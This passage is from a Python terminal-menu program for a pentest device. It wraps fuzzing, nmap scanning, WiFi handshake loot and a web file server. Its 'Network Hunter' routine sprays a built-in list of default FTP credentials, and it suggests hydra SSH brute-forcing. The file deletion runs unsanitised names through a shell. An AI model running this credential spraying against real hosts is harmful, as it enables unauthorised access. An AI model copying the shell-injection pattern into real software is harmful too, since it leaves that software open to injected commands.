        # Extract hostname from URL for Host header
        try:
            from urllib.parse import urlparse as _up
            _parsed = _up(target)
            host = _parsed.hostname or target
        except Exception:
            host = re.sub(r'^https?://', '', target).split('/')[0].split(':')[0]
        cmd = f"ffuf -u {target} -w {wl} -H 'Host: FUZZ.{host}' -t 10 -c"
        if use_ac:
            cmd += " -ac"
        elif fc:
            cmd += f" -mc all -fc {fc}"
    elif action == "gobdir":
        cmd = f"gobuster dir -u {target} -w {wl} -t 10 --no-error -q"
        if wc_detected:
            cmd += " --wildcard"  # force past gobuster's own WC check
        if extensions:
            cmd += f" -x {extensions}"
        if wc_detected and wc_sizes:
            # Filter noise via grep (works on all gobuster versions)
            patterns = "|".join(rf"\[Size: {s}\]" for s in wc_sizes.split(","))
            cmd += f' | grep -vE "{patterns}"'
    elif action == "gobdns":
        cmd = f"gobuster dns -d {target} -w {wl} -t 10 --no-error -q --wildcard"
    elif action == "gobvhost":
        cmd = f"gobuster vhost -u {target} -w {wl} -t 10 --no-error -q"
        if wc_detected:
            cmd += " --wildcard"
        if wc_detected and wc_sizes:
            patterns = "|".join(rf"\[Size: {s}\]" for s in wc_sizes.split(","))
            cmd += f' | grep -vE "{patterns}"'

    run_cmd(stdscr, cmd, "fuzz", target, 300)

# ── Network Utils ──────────────────────────────────────
def network_menu(stdscr):
    action = pick_list(stdscr, "Network Utils", [
        ("My IP / Interfaces", "ip"),
        ("WiFi Status", "wifi"),
        ("DNS Lookup", "dns"),
        ("Ping Host", "ping"),
        ("Active Connections", "conn"),
        ("ARP Table", "arp"),
        ("Traceroute", "trace"),
        ("Speed Test (curl)", "speed"),
    ])
    if not action: return
    if action == "ip": run_cmd_quick(stdscr, "ip -br addr")
    elif action == "wifi": run_cmd_quick(stdscr, "iwconfig 2>/dev/null")
    elif action == "conn": run_cmd_quick(stdscr, "ss -tunap")
    elif action == "arp": run_cmd_quick(stdscr, "arp -a")
    elif action == "dns":
        t = get_input(stdscr, "Domain");
        if t: run_cmd(stdscr, f"dig {t} ANY +short", "misc", f"dns_{t}")
    elif action == "ping":
        t = get_input(stdscr, "Host")
        if t: run_cmd_quick(stdscr, f"ping -c 4 {t}")
    elif action == "trace":
        t = get_input(stdscr, "Host")
        if t: run_cmd(stdscr, f"traceroute {t}", "misc", f"trace_{t}", 60)
    elif action == "speed":
        run_cmd_quick(stdscr, "curl -so /dev/null -w 'Download: %{speed_download} bytes/s\\nTime: %{time_total}s\\n' http://speedtest.tele2.net/1MB.zip")

# ── File Browser ───────────────────────────────────────
def file_browser(stdscr, start_path="/home/pi"):
    path = start_path
    sel = 0
    while True:
        try:
            entries = sorted(os.listdir(path))
        except PermissionError:
            show_msg(stdscr, "Permission denied", 7); return
        # Add .. for parent nav
        items = [".."] + entries if path != "/" else entries
        if not items: items = ["(empty)"]

        stdscr.clear(); h, w = stdscr.getmaxyx(); draw_header(stdscr, w)
        # Show current path
        disp_path = path if len(path) < w-4 else "..." + path[-(w-7):]
        try: stdscr.addnstr(1, 1, disp_path, w-2, curses.color_pair(7)|curses.A_BOLD)
        except curses.error: pass

        vis = h - 5; start = max(0, sel - vis + 1)
        for i, idx in enumerate(range(start, min(len(items), start+vis))):
            y = i + 3
            if y >= h-1: break
            name = items[idx]
            full = os.path.join(path, name)
            is_dir = os.path.isdir(full) if name != "(empty)" else False
            prefix = "📁 " if is_dir else "   "
            if name == "..": prefix = "⬆  "
            if idx == sel:
                try: stdscr.addnstr(y, 0, f" >>>{prefix}{name}".ljust(w), curses.color_pair(2)|curses.A_BOLD)
                except curses.error: pass
            else:
                try: stdscr.addnstr(y, 3, f"{prefix}{name}", curses.color_pair(6) if is_dir else curses.color_pair(3))
                except curses.error: pass

        draw_footer(stdscr, h, w, "F/X Nav  C Open  Z Back  D Del")
        stdscr.refresh()
        k = stdscr.getch()
        if k in (curses.KEY_UP, ord('f'), ord('F')): sel = max(0, sel-1)
        elif k in (curses.KEY_DOWN, ord('x'), ord('X')): sel = min(len(items)-1, sel+1)
        elif k in (curses.KEY_ENTER, 10, 13, ord('c'), ord('C')):
            if items[sel] == "(empty)": continue
            if items[sel] == "..":
                path = os.path.dirname(path); sel = 0
            else:
                full = os.path.join(path, items[sel])
                if os.path.isdir(full):
                    path = full; sel = 0
                else:
                    # View file
                    view_file(stdscr, full)
        elif k in (ord('d'), ord('D')):
            if items[sel] not in ["..","(empty)"]:
                full = os.path.join(path, items[sel])
                if confirm(stdscr, f"Delete {items[sel]}?"):
                    try:
                        if os.path.isdir(full):
                            subprocess.run(f"rm -rf '{full}'", shell=True)
                        else:
                            os.remove(full)
                        sel = max(0, sel-1)
                    except: show_msg(stdscr, "Delete failed", 7)
        elif k in (27, ord('z'), ord('Z')): return
        elif k in (ord('q'), ord('Q')): return

def glh_pretty(filepath):
    """Pretty-print GoLinHound OpenGraph JSON into readable report lines."""
    try:
        with open(filepath) as f:
            data = json.load(f)
    except:
        return None
    graph = data.get("graph", {})
    nodes = graph.get("nodes", [])
    edges = graph.get("edges", [])
    if not nodes:
        return None

    lines = []
    node_map = {}
    for n in nodes:
        nid = n.get("id", "")
        props = n.get("properties", {})
        kind = n.get("kinds", [""])[0].replace("GLH_", "")
        name = props.get("name", props.get("FQDN", nid[:12]))
        node_map[nid] = {"kind": kind, "name": name}

    computers = [n for n in nodes if "SSHComputer" in str(n.get("kinds", []))]
    users = [n for n in nodes if "SSHUser" in str(n.get("kinds", []))]

    lines.append("═══GoLinHound Report═══")
    lines.append("")

    for comp in computers:
        cid = comp["id"]
        cname = comp.get("properties", {}).get("FQDN", comp.get("properties", {}).get("name", "?"))
        lines.append(f"╔═ Host: {cname}")

        host_users = [u for u in users if u["id"].endswith(f"@{cid}")]
        if host_users:
            lines.append("║")
            lines.append("║  Users:")
            for u in host_users:
                uname = u.get("properties", {}).get("name", "?")
                uid = u["id"]
                user_edges = [e for e in edges if e.get("start", {}).get("value") == uid]
                perms = []
                for e in user_edges:
                    ek = e.get("kind", "").replace("GLH_", "")
                    props = e.get("properties", {})
                    if ek == "CanSudo":
                        cmds = props.get("Commands", "")
                        pw = "no password" if not props.get("PasswordRequired", True) else "password required"
                        perms.append(f"sudo ({pw})")
                        for cmd_line in cmds.split("\n"):
                            cmd_line = cmd_line.strip()
                            if cmd_line:
                                perms.append(f"  > {cmd_line}")
                    elif ek == "IsRoot":
                        perms.append("ROOT")
                    elif ek == "HasPrivateKey":
                        keyfile = props.get("Path", "")
                        enc = props.get("Encrypted", "?")
                        perms.append(f"SSH key: {keyfile} (enc={enc})")
                    else:
                        perms.append(ek)

                lines.append(f"║    {uname}")
                for p in perms:
                    lines.append(f"║      {p}")

        trust_edges = [e for e in edges
                      if e.get("start", {}).get("value") == cid
                      and "Impersonate" not in e.get("kind", "")]
        if trust_edges:
            lines.append("║")
            lines.append("║  Trust Relationships:")
            for e in trust_edges:
                ek = e.get("kind", "").replace("GLH_", "")
                target_id = e.get("end", {}).get("value", "")
                target_name = node_map.get(target_id, {}).get("name", target_id[:20])
                lines.append(f"║    {ek} > {target_name}")

        lines.append("╚═══════════════════════")
        lines.append("")

    lines.append(f"Total: {len(computers)} hosts, {len(users)} users, {len(edges)} edges")
    return lines

def view_file(stdscr, path):
    """View a text file with scrolling. Pretty-prints GoLinHound JSON."""
    fname = os.path.basename(path)
    # Try GoLinHound pretty-print for bloodhound JSON files
    if "golinhound" in fname or "glh" in fname:
        pretty = glh_pretty(path)
        if pretty:
            lines = [l + "\n" for l in pretty]
            _scroll_view(stdscr, lines, f"GoLinHound: {fname}")
            return
    # Try pretty-printing any JSON file
    if path.endswith(".json") or path.endswith(".txt"):
        try:
            with open(path, 'r') as f:
                raw = f.read(200)
            if '"graph"' in raw and '"nodes"' in raw:
                pretty = glh_pretty(path)
                if pretty:
                    lines = [l + "\n" for l in pretty]
                    _scroll_view(stdscr, lines, f"GoLinHound: {fname}")
                    return
        except: pass
    # Default: raw text view
    try:
        with open(path, 'r', errors='replace') as f:
            lines = f.readlines()[:500]
    except:
        show_msg(stdscr, "Cannot read file", 7); return
    _scroll_view(stdscr, lines, f"{fname} ({len(lines)} lines)")

def _scroll_view(stdscr, lines, title):
    """Scrollable text viewer for loot and reports."""
    top = 0
    while True:
        stdscr.clear(); h, w = stdscr.getmaxyx(); draw_header(stdscr, w)
        try: stdscr.addnstr(1, 1, title[:w-2], w-2, curses.color_pair(7))
        except curses.error: pass
        vis = h - 4
        for i in range(min(vis, len(lines)-top)):
            try: stdscr.addnstr(i+2, 0, lines[top+i].rstrip()[:w], curses.color_pair(3))
            except curses.error: pass
        # Show scroll position
        if len(lines) > vis:
            pct = int((top / max(1, len(lines)-vis)) * 100) if len(lines) > vis else 100
            draw_footer(stdscr, h, w, f"F/X Scroll  Z Back  [{pct}%]")
        else:
            draw_footer(stdscr, h, w, "Z Back")
        stdscr.refresh()
        k = stdscr.getch()
        if k in (curses.KEY_UP, ord('f'), ord('F')): top = max(0, top-1)
        elif k in (curses.KEY_DOWN, ord('x'), ord('X')): top = min(max(0,len(lines)-vis), top+1)
        elif k in (27, ord('z'), ord('Z'), ord('q'), ord('Q')): return

# ── Loot Browser ───────────────────────────────────────
def clean_handshakes(stdscr):
    """Delete handshake capture files that don't contain a valid WPA handshake."""
    hs_dir = f"{LOOT_DIR}/wifi/handshakes"
    caps = glob.glob(f"{hs_dir}/*.cap")
    if not caps:
        show_msg(stdscr, "No capture files found", 7)
        return
    curses.endwin()
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Checking {len(caps)} capture files...\n")
    keep = []
    remove = []
    for cap in sorted(caps):
        base = os.path.basename(cap)
        try:
            r = subprocess.run(f"sudo aircrack-ng {cap} 2>&1",
                shell=True, capture_output=True, text=True, timeout=10)
            if "1 handshake" in r.stdout.lower():
                print(f"  \033[1;32m[KEEP]\033[0m {base} — valid handshake")
                keep.append(cap)
            else:
                print(f"  \033[1;31m[DEL ]\033[0m {base} — no handshake")
                remove.append(cap)
        except:
            print(f"  \033[1;33m[SKIP]\033[0m {base} — check failed")
    if not remove:
        print(f"\n\033[1;32m[+] All captures have valid handshakes!\033[0m")
    else:
        print(f"\n  Keeping: {len(keep)}  Removing: {len(remove)}")
        print(f"\n  Delete {len(remove)} empty captures? (y/n) ", end="", flush=True)
        ch = sys.stdin.read(1) if sys.stdin.readable() else 'n'
        if ch.lower() == 'y':
            deleted = 0
            for cap in remove:
                # Delete .cap and all associated files (csv, kismet, log)
                prefix = cap.rsplit('.cap', 1)[0]
                for f in glob.glob(f"{prefix}*"):
                    try: os.remove(f); deleted += 1
                    except: pass
            print(f"\n\033[1;32m[+] Deleted {deleted} files\033[0m")
        else:
            print(f"\n\033[1;33m[*] Cancelled\033[0m")
    print(f"\nPress any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

def loot_browser(stdscr):
    cat = pick_list(stdscr, "Loot Categories", [
        (f"WiFi Scans      ({count_loot('wifi/scans')} files)", "wifi/scans"),
        (f"WiFi Handshakes ({count_loot('wifi/handshakes')} files)", "wifi/handshakes"),
        (f"WiFi Deauths    ({count_loot('wifi/deauths')} files)", "wifi/deauths"),
        (f"Nmap            ({count_loot('nmap')} files)", "nmap"),
        (f"Recon           ({count_loot('recon')} files)", "recon"),
        (f"Vuln            ({count_loot('vuln')} files)", "vuln"),
        (f"Fuzzing         ({count_loot('fuzz')} files)", "fuzz"),
        (f"BLE             ({count_loot('ble')} files)", "ble"),
        (f"Responder       ({count_loot('responder')} files)", "responder"),
        (f"Impacket        ({count_loot('impacket')} files)", "impacket"),
        (f"BloodHound      ({count_loot('bloodhound')} files)", "bloodhound"),
        (f"ExploitDB       ({count_loot('exploitdb')} files)", "exploitdb"),
        (f"NetExec         ({count_loot('netexec')} files)", "netexec"),
        (f"RouterSploit    ({count_loot('routersploit')} files)", "routersploit"),
        (f"Misc            ({count_loot('misc')} files)", "misc"),
        ("Clean Handshakes (remove empty)", "clean_hs"),
        ("Browse All Loot", "all"),
    ])
    if not cat: return
    if cat == "clean_hs":
        clean_handshakes(stdscr)
    elif cat == "all":
        file_browser(stdscr, LOOT_DIR)
    else:
        file_browser(stdscr, f"{LOOT_DIR}/{cat}")

def count_loot(cat):
    try: return len(os.listdir(f"{LOOT_DIR}/{cat}"))
    except: return 0

# ── Terminal ───────────────────────────────────────────
def drop_terminal(stdscr):
    curses.endwin()
    # Reload TCA8418 SYM layer keymap so symbols work in bash
    sym_map = "/usr/share/keymaps/zillaos_sym.map"
    if os.path.exists(sym_map):
        subprocess.run(["loadkeys", sym_map], capture_output=True)
    print("\n\033[1;31m[ZillaStrike]\033[0m Dropping to shell. Type 'exit' to return.\n")
    subprocess.run("/bin/bash", shell=False)
    print("\n\033[1;31m[ZillaStrike]\033[0m Welcome back.\n")
    time.sleep(0.5)
    stdscr.refresh(); curses.doupdate()

# ── Web File Server ────────────────────────────────────
def web_server_status():
    try:
        with open(WEB_PID_FILE) as f: pid = int(f.read().strip())
        os.kill(pid, 0)  # Check if running
        return pid
    except: return None

def start_web_server():
    pid = web_server_status()
    if pid:
        # Verify it's actually listening, not a stale PID
        r = subprocess.run("ss -tlnp | grep :8080", shell=True, capture_output=True, text=True)
        if r.stdout.strip(): return pid
        # Stale PID — kill it and clean up
        try: os.kill(pid, signal.SIGTERM)
        except: pass
        try: os.remove(WEB_PID_FILE)
        except: pass
        time.sleep(0.5)
    # Kill anything already on port 8080
    subprocess.run("fuser -k 8080/tcp 2>/dev/null", shell=True, timeout=3)
    time.sleep(0.5)
    # Open firewall port if nftables/iptables active
    subprocess.run("sudo iptables -I INPUT -p tcp --dport 8080 -j ACCEPT 2>/dev/null", shell=True, timeout=3)
    subprocess.run("sudo nft add rule inet filter input tcp dport 8080 accept 2>/dev/null", shell=True, timeout=3)
    # Start the web file server — log errors for debugging
    log = open("/tmp/zillawebserver.log", "w")
    subprocess.Popen(
        ["python3", "/usr/local/bin/zillawebserver"],
        stdout=log, stderr=log,
        start_new_session=True
    )
    time.sleep(2)
    # Verify it actually started and is listening
    r = subprocess.run("ss -tlnp | grep :8080", shell=True, capture_output=True, text=True)
    if r.stdout.strip():
        return web_server_status()
    return None

def stop_web_server():
    pid = web_server_status()
    if pid:
        try: os.kill(pid, signal.SIGTERM)
        except: pass
        try: os.remove(WEB_PID_FILE)
        except: pass

def web_transfer_menu(stdscr):
    ip = get_my_ip()
    pid = web_server_status()
    status = f"RUNNING (:{8080})" if pid else "STOPPED"
    action = pick_list(stdscr, f"Web Transfer [{status}]", [
        ("Start Server", "start"),
        ("Stop Server", "stop"),
        ("Show Connection Info", "info"),
    ])
    if not action: return
    if action == "start":
        p = start_web_server()
        if p:
            show_msg(stdscr, f"Server at http://{ip}:8080", 6)
        else:
            show_msg(stdscr, "Failed to start server", 7)
    elif action == "stop":
        stop_web_server()
        show_msg(stdscr, "Server stopped", 7)
    elif action == "info":
        curses.endwin()
        ip = get_my_ip()  # Refresh IP
        pid = web_server_status()
        r = subprocess.run("ss -tlnp | grep :8080", shell=True, capture_output=True, text=True)
        listening = bool(r.stdout.strip())
        if pid and listening:
            status_str = "\033[1;32mRUNNING\033[0m"
        elif pid:
            status_str = "\033[1;33mPID exists but NOT listening\033[0m"
        else:
            status_str = "\033[1;31mSTOPPED\033[0m"
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Web Server")
        print(f"Status: {status_str}")
        print(f"URL: \033[1;37mhttp://{ip}:8080\033[0m")
        print(f"Serves: /home/pi")
        print(f"\nOpen URL on same WiFi network.")
        if not listening:
            print(f"\n\033[1;31mServer not listening!\033[0m")
            try:
                with open("/tmp/zillawebserver.log") as f:
                    err = f.read().strip()
                if err:
                    for line in err.split('\n')[:3]:
                        print(f"  {line[:45]}")
            except: pass
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

# ── Settings ───────────────────────────────────────────
def _factory_reset(stdscr):
    """Factory reset — restore device to fresh-image state."""
    curses.endwin()
    print("\033[1;31m")
    print("╔══════════════════════════════════════╗")
    print("║       ⚠  FACTORY RESET  ⚠           ║")
    print("║                                      ║")
    print("║  This will:                          ║")
    print("║  • Remove first-boot flag            ║")
    print("║  • Delete saved WiFi connections      ║")
    print("║  • Regenerate SSH host keys on boot  ║")
    print("║  • Reset password to default (pi)    ║")
    print("╚══════════════════════════════════════╝")
    print("\033[0m")

    # Ask about loot
    print("\033[1;33m[?] Also delete all loot files? (y/N): \033[0m", end="", flush=True)
    try:
        resp = input().strip().lower()
    except (EOFError, KeyboardInterrupt):
        print("\n\033[1;31m[!] Cancelled\033[0m")
        print("\nPress any key..."); wait_key()
        stdscr.refresh(); curses.doupdate()
        return
    delete_loot = resp in ("y", "yes")

    # Final confirmation
    print("\033[1;31m[!] ARE YOU SURE? Device will need re-setup after reboot.")
    print("[!] Type YES to confirm: \033[0m", end="", flush=True)
    try:
        cfm = input().strip()
    except (EOFError, KeyboardInterrupt):
        cfm = ""
    if cfm != "YES":
        print("\033[1;32m[+] Cancelled — no changes made\033[0m")
        print("\nPress any key..."); wait_key()
        stdscr.refresh(); curses.doupdate()
        return

    errors = []
    # 1. Remove first-boot flag
    print("\033[1;34m[*] Removing first-boot flag...\033[0m")
    r = subprocess.run("sudo rm -f /etc/zilla-firstboot-done", shell=True)
    if r.returncode != 0: errors.append("first-boot flag")
    else: print("\033[1;32m[+] First-boot flag removed\033[0m")

    # 2. Delete WiFi connections
    print("\033[1;34m[*] Deleting saved WiFi connections...\033[0m")
    r = subprocess.run("sudo rm -f /etc/NetworkManager/system-connections/*", shell=True)
    if r.returncode != 0: errors.append("WiFi connections")
    else: print("\033[1;32m[+] WiFi connections deleted\033[0m")

    # 3. Delete SSH host keys (regenerated on next boot)
    print("\033[1;34m[*] Removing SSH host keys...\033[0m")
    r = subprocess.run("sudo rm -f /etc/ssh/ssh_host_*", shell=True)
    if r.returncode != 0: errors.append("SSH host keys")
    else: print("\033[1;32m[+] SSH host keys removed (will regenerate on boot)\033[0m")

    # 4. Reset password to default
    print("\033[1;34m[*] Resetting pi password to default...\033[0m")
    r = subprocess.run("echo 'pi:pi' | sudo chpasswd", shell=True)
    if r.returncode != 0: errors.append("password reset")
    else: print("\033[1;32m[+] Password reset to default (pi:pi)\033[0m")

    # 5. Clear bash history
    print("\033[1;34m[*] Clearing shell history...\033[0m")
    subprocess.run("history -c 2>/dev/null; rm -f ~/.bash_history /home/pi/.bash_history", shell=True)
    print("\033[1;32m[+] Shell history cleared\033[0m")

    # 6. Optionally delete loot
    if delete_loot:
        print("\033[1;34m[*] Deleting loot files...\033[0m")
        subprocess.run(f"rm -rf {LOOT_DIR}/*", shell=True)
        ensure_loot()
        print("\033[1;32m[+] Loot files deleted\033[0m")

    if errors:
        print(f"\033[1;33m[!] Warnings: failed to clean {', '.join(errors)}\033[0m")

    print("\n\033[1;32m[+] Factory reset complete!\033[0m")
    print("\033[1;33m[*] Reboot to start fresh setup.\033[0m")
    print("\033[1;33m[?] Reboot now? (y/N): \033[0m", end="", flush=True)
    try:
        rb = input().strip().lower()
    except (EOFError, KeyboardInterrupt):
        rb = ""
    if rb in ("y", "yes"):
        subprocess.run("sudo reboot", shell=True)
    else:
        print("\nPress any key..."); wait_key()
        stdscr.refresh(); curses.doupdate()


def settings_menu(stdscr):
    action = pick_list(stdscr, "Settings", [
        ("System Info", "sysinfo"),
        ("Disk Usage", "disk"),
        ("Memory Usage", "mem"),
        ("CPU Temp", "temp"),
        ("Uptime", "uptime"),
        ("Clear Loot Files", "clear_loot"),
        ("Check for Updates", "ota"),
        ("Factory Reset", "factory"),
        ("Reboot", "reboot"),
        ("Shutdown", "shutdown"),
    ])
    if not action: return
    if action == "ota":
        ota_menu(stdscr)
        return
    if action == "factory":
        _factory_reset(stdscr)
        return
    if action == "sysinfo":
        run_cmd_quick(stdscr,
            "echo '── ZillaOS System Info ──' && "
            "echo \"Hostname: $(hostname)\" && echo \"Kernel: $(uname -r)\" && "
            "echo \"Arch: $(uname -m)\" && echo \"Uptime: $(uptime -p)\" && "
            "echo \"IP: $(hostname -I)\" && "
            "echo \"Disk: $(df -h / | tail -1 | awk '{print $3\"/\"$2\" (\"$5\" used)\"}')\" && "
            "echo \"RAM: $(free -h | awk '/Mem:/{print $3\"/\"$2}')\"")
    elif action == "disk": run_cmd_quick(stdscr, "df -h /")
    elif action == "mem": run_cmd_quick(stdscr, "free -h")
    elif action == "temp": run_cmd_quick(stdscr, "vcgencmd measure_temp 2>/dev/null || echo N/A")
    elif action == "uptime": run_cmd_quick(stdscr, "uptime")
    elif action == "clear_loot":
        if confirm(stdscr, "Delete ALL loot files?"):
            subprocess.run(f"rm -rf {LOOT_DIR}/*", shell=True)
            ensure_loot()
            show_msg(stdscr, "Loot cleared", 6)
    elif action == "reboot":
        if confirm(stdscr, "Reboot?"): run_cmd_quick(stdscr, "sudo reboot")
    elif action == "shutdown":
        if confirm(stdscr, "Shutdown?"): run_cmd_quick(stdscr, "sudo shutdown -h now")

# ── Network Hunter ────────────────────────────────────
def nethunter_menu(stdscr):
    """Network Hunter — red team network enumeration and credential spraying.
    Ported from Hackazillarex's Shark Jack Display payload."""

    # Shared state across sub-menus
    scan_file = "/tmp/nh_scan_results.txt"
    nh_loot = f"{LOOT_DIR}/misc"
    os.makedirs(nh_loot, exist_ok=True)

    # FTP credential list from original payload
    ftp_creds = [
        "anonymous:", "anonymous:anonymous", "anonymous:email@example.com",
        "guest:", "guest:guest", "guest:password",
        "admin:admin", "admin:password", "admin:12345", "admin:123456",
        "ftp:ftp", "test:test", "test:password",
        "root:root", "root:toor", "root:password",
        "user:user", "user:password", "user:12345",
        "ftpuser:ftpuser", "ftpuser:password",
    ]

    def plog(color, msg):
        colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33"}
        c = colors.get(color, "37")
        print(f"\033[1;{c}m{msg}\033[0m")
        sys.stdout.flush()

    def log_both(msg, color="blue", f_handle=None):
        plog(color, msg)
        if f_handle:
            f_handle.write(msg + "\n")
            f_handle.flush()

    def get_targets_by_port(port):
        """Parse scan_file for hosts with a given port open."""
        if not os.path.exists(scan_file):
            return []
        targets = []
        current_ip = ""
        with open(scan_file) as f:
            for line in f:
                if 'Nmap scan report for' in line:
                    current_ip = line.split()[-1]
                if f"{port}/tcp" in line and "open" in line and current_ip:
                    targets.append(current_ip)
        return targets

    def pick_iface(stdscr):
        iface_choice = pick_list(stdscr, "Network Hunter - Interface", [
            ("wlan0 (WiFi)", "wlan0"),
            ("eth0 (Ethernet)", "eth0"),
        ])
        return iface_choice

    # ── Sub-action: Network Scan ──
    def nh_scan(stdscr):
        iface = pick_iface(stdscr)
        if not iface:
            return
        curses.endwin()

        ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
        outpath = f"{nh_loot}/nethunter_scan_{ts}.txt"

        plog("red", "")
        plog("red", "  ╔═══════════════════════════════╗")
        plog("red", "  ║   Network Hunter v1.0         ║")
        plog("red", "  ║   by Hackazillarex            ║")
        plog("red", "  ╚═══════════════════════════════╝")
        print()

        with open(outpath, 'w') as out:
            log_both("=== Network Hunter v1.0 ===", "red", out)
            log_both(f"Timestamp: {ts}", "blue", out)

            # Get network info
            try:
                ip_r = subprocess.run(f"ip -o -4 addr show {iface} | awk '{{print $4}}' | cut -d/ -f1",
                    shell=True, capture_output=True, text=True, timeout=5)
                my_ip = ip_r.stdout.strip()
                gw_r = subprocess.run("ip route | awk '/default/ {print $3}'",
                    shell=True, capture_output=True, text=True, timeout=5)
                gateway = gw_r.stdout.strip()
                cidr_r = subprocess.run(f"ip -4 route show dev {iface} | awk '/scope link/ {{print $1}}'",
                    shell=True, capture_output=True, text=True, timeout=5)
                cidr = cidr_r.stdout.strip()
            except:
                my_ip = ""; gateway = ""; cidr = ""

            if not cidr:
                try:
                    ip_r = subprocess.run(f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}'",
                        shell=True, capture_output=True, text=True, timeout=5)
                    cidr = ip_r.stdout.strip().split('\n')[0]
                except:
                    pass

            if not cidr:
                plog("red", "[!] No network detected")
                print("\nPress any key...")
                wait_key()
                return

            log_both(f"  My IP:   {my_ip}", "green", out)
            log_both(f"  Gateway: {gateway}", "green", out)
            log_both(f"  Network: {cidr}", "green", out)
            log_both("════════════════════════════════", "blue", out)

            # Ping sweep
            plog("blue", "[*] Ping sweep...")
            try:
                r = subprocess.run(f"nmap -sn {cidr}",
                    shell=True, capture_output=True, text=True, timeout=120)
                live = len([l for l in r.stdout.split('\n') if 'Nmap scan report' in l])
            except:
                live = 0
            log_both(f"[+] Live hosts: {live}", "green", out)

            # Port scan
            ports = "21,22,53,88,135,139,389,443,445,1337,3268,3269,3389,5985,5986,8000,8080,8081,8082,8090,8443,8888,9000,5000,3000,9100"
            plog("blue", f"[*] Scanning {live} hosts on {len(ports.split(','))} ports...")
            plog("yellow", "[*] This may take a few minutes...")

            try:
                r = subprocess.run(f"nmap -sS -p {ports} -sV {cidr}",
                    shell=True, capture_output=True, text=True, timeout=600)
                with open(scan_file, 'w') as sf:
                    sf.write(r.stdout)
            except subprocess.TimeoutExpired:
                plog("yellow", "[!] Scan timed out (10min)")
            except Exception as e:
                plog("red", f"[!] Scan error: {e}")

            # Parse and display results
            log_both("", "blue", out)
            log_both("════════════════════════════════", "blue", out)
            log_both("ENUMERATED HOSTS & SERVICES", "yellow", out)
            log_both("════════════════════════════════", "blue", out)

            if os.path.exists(scan_file):
                with open(scan_file) as sf:
                    scan_text = sf.read()
                current_ip = ""
                for line in scan_text.split('\n'):
                    if 'Nmap scan report for' in line:
                        current_ip = line.split()[-1]
                    if '/tcp' in line and 'open' in line and current_ip:
                        parts = line.split()
                        port_proto = parts[0] if parts else ""
                        service = parts[2] if len(parts) >= 3 else ""
                        log_both(f"  {current_ip} | {port_proto} ({service})", "green", out)

            log_both("", "blue", out)
            log_both("[+] Scan complete — saved to loot", "green", out)
            log_both(f"[+] {outpath}", "blue", out)

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Sub-action: FTP Spray ──
    def nh_ftp(stdscr):
        nonlocal ftp_creds
        if not os.path.exists(scan_file):
            show_msg(stdscr, "Run Network Scan first!", 7)
            return

        # Let user add custom creds before spraying
        cred_action = pick_list(stdscr, "FTP Credentials", [
            (f"Use defaults ({len(ftp_creds)} creds)", "default"),
            ("Add user:pass first", "add"),
        ])
        if not cred_action: return

        if cred_action == "add":
            new_cred = get_input(stdscr, "user:pass")
            if new_cred and ":" in new_cred:
                ftp_creds.append(new_cred.strip())
                show_msg(stdscr, f"Added! Now {len(ftp_creds)} creds", 3)
            elif new_cred:
                show_msg(stdscr, "Format: user:pass", 7)
                return

        curses.endwin()

        ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
        outpath = f"{nh_loot}/nethunter_ftp_{ts}.txt"

        plog("red", "\n[Network Hunter] FTP Credential Spray")
        print()

        with open(outpath, 'w') as out:
            log_both("=== FTP Credential Spray ===", "red", out)
            log_both(f"Timestamp: {ts}", "blue", out)

            targets = get_targets_by_port("21")
            if not targets:
                log_both("[*] No FTP targets found", "yellow", out)
            else:
                log_both(f"[*] Found {len(targets)} FTP target(s)", "blue", out)
                for ip in targets:
                    log_both(f"\n  [{ip}]", "blue", out)

                    # Check if FTP is responding
                    try:
                        r = subprocess.run(f"timeout 2 bash -c 'echo > /dev/tcp/{ip}/21'",
                            shell=True, capture_output=True, timeout=5)
                        if r.returncode != 0:
                            log_both(f"    Port 21 not responding", "yellow", out)
                            continue
                    except:
                        log_both(f"    Port 21 not responding", "yellow", out)
                        continue

                    found = False
                    for cred in ftp_creds:
                        parts = cred.split(':', 1)
                        user = parts[0]
                        pw = parts[1] if len(parts) > 1 else ""

                        try:
                            r = subprocess.run(
                                ["curl", "-s", "--connect-timeout", "2",
                                 "-u", f"{user}:{pw}", f"ftp://{ip}/"],
                                capture_output=True, timeout=8)
                            # curl exit 19 = login ok (RETR response)
                            if r.returncode == 19 or r.returncode == 0:
                                log_both(f"    ✓ {user}:{pw}", "green", out)
                                found = True
                        except:
                            continue

                    if found:
                        log_both(f"\n    Next Steps:", "yellow", out)
                        log_both(f"      ftp {ip}", "blue", out)
                        log_both(f"      ls -la / get <file>", "blue", out)
                    else:
                        log_both(f"    No valid creds found", "yellow", out)

            log_both(f"\n[+] Saved: {outpath}", "green", out)

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Sub-action: SSH Recon ──
    def nh_ssh(stdscr):
        if not os.path.exists(scan_file):
            show_msg(stdscr, "Run Network Scan first!", 7)
            return
        curses.endwin()

        ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
        outpath = f"{nh_loot}/nethunter_ssh_{ts}.txt"

        plog("red", "\n[Network Hunter] SSH Reconnaissance")
        print()

        with open(outpath, 'w') as out:
            log_both("=== SSH Reconnaissance ===", "red", out)
            targets = get_targets_by_port("22")
            if not targets:
                log_both("[*] No SSH targets found", "yellow", out)
            else:
                for ip in targets:
                    log_both(f"\n  [{ip}]", "green", out)
                    log_both(f"    ✓ SSH on port 22", "green", out)
                    log_both(f"    Next Steps:", "yellow", out)
                    log_both(f"      hydra -L users.txt -P pass.txt ssh://{ip}", "blue", out)
                    log_both(f"      ssh-keyscan -t rsa {ip}", "blue", out)
                    log_both(f"      ssh -v {ip} 2>&1 | grep version", "blue", out)

            log_both(f"\n[+] Saved: {outpath}", "green", out)

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Sub-action: SMB Enum ──
    def nh_smb(stdscr):
        if not os.path.exists(scan_file):
            show_msg(stdscr, "Run Network Scan first!", 7)
            return
        curses.endwin()

